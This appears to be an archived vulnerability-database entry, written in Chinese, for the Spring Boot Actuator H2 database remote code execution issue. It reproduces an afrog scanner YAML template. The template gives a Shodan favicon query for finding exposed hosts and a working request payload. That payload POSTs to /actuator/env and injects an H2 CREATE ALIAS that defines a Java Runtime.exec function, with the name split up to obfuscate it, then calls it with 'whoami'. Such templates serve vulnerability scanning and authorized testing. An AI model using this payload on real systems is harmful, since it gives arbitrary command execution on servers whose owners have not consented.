---
title: 'springboot-h2-db-rce: Spring Boot H2 Database RCE'
cve: ''
severity: 高危
type: ''
vendor: spring
product: springboot h2 db
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/springboot-h2-db-rce.yaml
biupoc_url: https://poc.biu.life/ti/HeWJycnfloMeHD0YfMGy4K73eTOluECcXegX6go7KEiTMNsU1eKy9V6W5e0P8v-oP7asRZCLhb3tzkZTsYq4LfKC2ts
references:
- https://github.com/spaceraccoon/spring-boot-actuator-h2-rce
- https://spaceraccoon.dev/remote-code-execution-in-three-acts-chaining-exposed-actuators-and-h2-database/
- https://beaglesecurity.com/blog/vulnerability/spring-boot-h2-database-rce.html
- https://github.com/myh0st/scripts/blob/master/springboot-h2-db-rce.py
- https://medium.com/r3d-buck3t/chaining-h2-database-vulnerabilities-for-rce-9b535a9621a2
- https://s4e.io/tools/spring-boot-h2-database-remote-code-execution
- https://www.cnblogs.com/KHZ521/p/14094979.html
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/Spring%20Boot/Spring%20Boot%20h2%20database%20query%20rce/
- http://www.ol4three.com/2021/01/22/WEB/Exploit/springboot/Spring-Boot-Actuator-H2-RCE%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0/
---

# springboot-h2-db-rce: Spring Boot H2 Database RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/HeWJycnfloMeHD0YfMGy4K73eTOluECcXegX6go7KEiTMNsU1eKy9V6W5e0P8v-oP7asRZCLhb3tzkZTsYq4LfKC2ts) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：springboot h2 db
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

shodan-query: http.favicon.hash:116323821

## PoC

```yaml
id: springboot-h2-db-rce

info:
  name: Spring Boot H2 Database RCE
  author: dwisiswant0
  severity: critical
  verified: true
  description: |
    shodan-query: http.favicon.hash:116323821
  reference:
    - https://spaceraccoon.dev/remote-code-execution-in-three-acts-chaining-exposed-actuators-and-h2-database
    - https://twitter.com/pyn3rd/status/1305151887964946432
    - https://www.veracode.com/blog/research/exploiting-spring-boot-actuators
    - https://github.com/spaceraccoon/spring-boot-actuator-h2-rce
  tags: springboot,actuator,h2database,rce
  created: 2023/08/05

rules:
  r0:
    request:
      method: POST
      path: /actuator/env
      headers:
        content-type: application/json
      body: |
        {
          "name":"spring.datasource.hikari.connection-test-query",
          "value":"CREATE ALIAS EXEC AS CONCAT('String shellexec(String cmd) throws java.io.IOException { java.util.Scanner s = new',' java.util.Scanner(Runtime.getRun','time().exec(cmd).getInputStream()); if (s.hasNext()) {return s.next();} throw new IllegalArgumentException(); }');CALL EXEC('whoami');"
        }
    expression: response.status == 200 && response.body.bcontains(b'"spring.datasource.hikari.connection-test-query":"CREATE ALIAS EXEC AS CONCAT')
expression: r0()
```

独立文件：[`pocs/2025/2025_springboot-h2-db-rce-spring-boot-h2-database-rce.yaml`](../../pocs/2025/2025_springboot-h2-db-rce-spring-boot-h2-database-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/springboot-h2-db-rce.yaml
- https://github.com/spaceraccoon/spring-boot-actuator-h2-rce
- https://spaceraccoon.dev/remote-code-execution-in-three-acts-chaining-exposed-actuators-and-h2-database/
- https://beaglesecurity.com/blog/vulnerability/spring-boot-h2-database-rce.html
- https://github.com/myh0st/scripts/blob/master/springboot-h2-db-rce.py
- https://medium.com/r3d-buck3t/chaining-h2-database-vulnerabilities-for-rce-9b535a9621a2
- https://s4e.io/tools/spring-boot-h2-database-remote-code-execution
- https://www.cnblogs.com/KHZ521/p/14094979.html
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/Spring%20Boot/Spring%20Boot%20h2%20database%20query%20rce/
- http://www.ol4three.com/2021/01/22/WEB/Exploit/springboot/Spring-Boot-Actuator-H2-RCE%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0/
